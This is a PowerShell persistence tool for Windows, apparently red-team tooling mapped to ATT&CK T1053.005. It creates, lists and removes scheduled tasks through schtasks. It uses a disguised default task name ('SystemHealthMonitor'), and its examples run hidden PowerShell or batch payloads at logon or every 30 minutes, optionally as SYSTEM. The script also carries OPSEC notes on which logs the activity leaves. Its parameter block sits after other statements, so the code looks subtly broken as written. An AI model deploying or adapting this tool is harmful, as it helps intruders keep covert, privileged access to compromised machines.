#Requires -Version 5.1
# ATT&CK: T1053.005 - Scheduled Task/Job: Scheduled Task
# OPSEC: Triggers 4104 (ScriptBlock logging), 4688 (schtasks.exe), 4698 (task created),
#        4702 (task updated), 4699 (task deleted). Task creation is logged in the
#        Microsoft-Windows-TaskScheduler/Operational event log. Task name and action are
#        visible to any user via 'schtasks /query'.

Set-StrictMode -Version Latest
$ErrorActionPreference = "Stop"

param(
    [Parameter(Mandatory)][ValidateSet("add","list","remove")][string]$Mode,
    [string]$Command  = "",
    [string]$TaskName = "SystemHealthMonitor",
    [ValidateSet("onlogon","onstart","minute","hourly","daily")][string]$Trigger = "onlogon",
    [int]$Interval    = 60,
    [switch]$System,
    [switch]$Help
)

if ($Help) {
    Get-Help $MyInvocation.MyCommand.Path -Detailed
    exit 1
}

<#
.SYNOPSIS
    Scheduled task persistence manager using schtasks LoLBin. No external tools required.

.DESCRIPTION
    Three modes: add a persistent scheduled task, list all tasks, remove by name.
    Task names default to innocuous-sounding strings. Supports common triggers (logon,
    startup, interval). With -System, registers the task to run as SYSTEM (requires admin).

.PARAMETER Mode
    add | list | remove

.PARAMETER Command
    Full command to execute (required for 'add').

.PARAMETER TaskName
    Name of the scheduled task. Default: SystemHealthMonitor.

.PARAMETER Trigger
    When the task fires. Options: onlogon, onstart, minute, hourly, daily. Default: onlogon.

.PARAMETER Interval
    For 'minute' trigger — interval in minutes. Default: 60.

.PARAMETER System
    Register the task to run as NT AUTHORITY\SYSTEM (requires admin).

.EXAMPLE
    # Persist on user logon
    .\schtask_persist.ps1 -Mode add -Command "powershell -w hidden -c C:\Windows\Temp\agent.ps1"

    # Run every 30 minutes as SYSTEM
    .\schtask_persist.ps1 -Mode add -Command "cmd /c C:\agent.bat" -Trigger minute -Interval 30 -System

    # Audit all tasks
    .\schtask_persist.ps1 -Mode list

    # Clean up
    .\schtask_persist.ps1 -Mode remove -TaskName SystemHealthMonitor
#>

switch ($Mode) {

    "add" {
        if ($Command -eq "") {
            Write-Host "[-] -Command is required for 'add' mode." -ForegroundColor Red
            exit 1
        }

        # Build schtasks argument list — use array to avoid Invoke-Expression injection risk
        $taskArgs = @('/create', '/tn', $TaskName, '/f')

        switch ($Trigger) {
            "onlogon" { $taskArgs += @('/sc', 'onlogon') }
            "onstart" { $taskArgs += @('/sc', 'onstart') }
            "minute"  { $taskArgs += @('/sc', 'minute', '/mo', "$Interval") }
            "hourly"  { $taskArgs += @('/sc', 'hourly') }
            "daily"   { $taskArgs += @('/sc', 'daily') }
        }

        $taskArgs += @('/tr', $Command)

        if ($System) {
            $taskArgs += @('/ru', 'NT AUTHORITY\SYSTEM')
        }
        # Omitting /ru lets schtasks default to the interactive user — more reliable than /ru ""

        Write-Host "[*] Creating scheduled task: $TaskName" -ForegroundColor Cyan
        Write-Host "    Trigger : $Trigger$(if ($Trigger -eq 'minute') { " (every $Interval min)" })" -ForegroundColor White
        Write-Host "    Command : $Command" -ForegroundColor White
        Write-Host "    RunAs   : $(if ($System) { 'SYSTEM' } else { 'current user' })" -ForegroundColor White

        $result = & schtasks @taskArgs 2>&1
        if ($LASTEXITCODE -eq 0) {
            Write-Host "[+] Task created: $TaskName" -ForegroundColor Green
        } else {
            Write-Host "[-] schtasks failed: $result" -ForegroundColor Red
            exit 1
        }
    }

    "list" {
        Write-Host "[*] Scheduled tasks:" -ForegroundColor Cyan
        & schtasks /query /fo LIST /v 2>$null |
            Select-String "TaskName|Status|Run As User|Task To Run" |
            ForEach-Object { Write-Host "    $_" -ForegroundColor White }
    }

    "remove" {
        Write-Host "[*] Removing task: $TaskName" -ForegroundColor Cyan
        $result = & schtasks /delete /tn $TaskName /f 2>&1
        if ($LASTEXITCODE -eq 0) {
            Write-Host "[+] Task removed: $TaskName" -ForegroundColor Green
        } else {
            Write-Host "[-] Failed: $result" -ForegroundColor Red
            exit 1
        }
    }
}
